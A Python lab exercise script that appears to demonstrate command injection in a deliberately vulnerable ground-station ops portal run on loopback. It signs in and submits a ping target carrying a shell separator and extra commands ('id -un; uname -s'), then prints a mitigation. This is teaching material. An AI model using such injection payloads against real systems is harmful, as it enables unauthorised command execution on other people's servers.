#!/usr/bin/env python3
"""Exercise 11: the antenna diagnostic builds a shell command line out of
the target field.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/station.py, antenna(): the target is interpolated into a
string and handed to a shell with shell=True. The shell, not the
application, decides where the data ends -- so a separator in the field
starts a second command.

The demonstration asks the station to report who it runs as. That answers
the question the exercise is really about (what would an attacker have?)
without doing anything to the machine.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def diagnose(client, target: str, value: str) -> str:
    form = urllib.parse.urlencode({"target": value}).encode()
    with client.open(f"{target}/ops/antenna", form, timeout=30) as response:
        body = response.read().decode("utf-8", "replace")
    block = re.findall(r"<pre>(.*?)</pre>", body, re.S)
    return html.unescape(block[-1]).strip() if block else ""


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in as {args.user}")

    normal = diagnose(client, args.target, "127.0.0.1")
    summary = next((l for l in normal.splitlines() if "packets transmitted" in l), normal[:60])
    print(f"[*] the diagnostic doing its job: {summary.strip()}")

    # One separator, then a command of our own. The ping still runs, so the
    # page looks like it worked -- which is how this goes unnoticed.
    probe = "127.0.0.1; id -un; uname -s"
    print(f"[*] same field: {probe!r}")
    out = diagnose(client, args.target, probe)
    extra = [l for l in out.splitlines() if l.strip() and "ping" not in l.lower()
             and "packets" not in l and "PING" not in l and "---" not in l
             and "rtt" not in l and "round-trip" not in l and "bytes from" not in l]
    if not extra:
        print("[-] no extra output; was the shell removed from the call?")
        return 1

    print("[+] the station answered with the output of a command it was never asked to run:")
    for line in extra[-3:]:
        print(f"    {line.strip()}")
    print("    there is no container here: that is the account the ground station runs as.")

    print()
    print("[*] mitigation: do not call a shell. subprocess.run([\"ping\", \"-c\", \"2\", target])")
    print("    with shell=False passes the target as one argument, whatever it")
    print("    contains. Validate it as an address or hostname first, and keep")
    print("    the diagnostic's privileges down to what ping needs.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
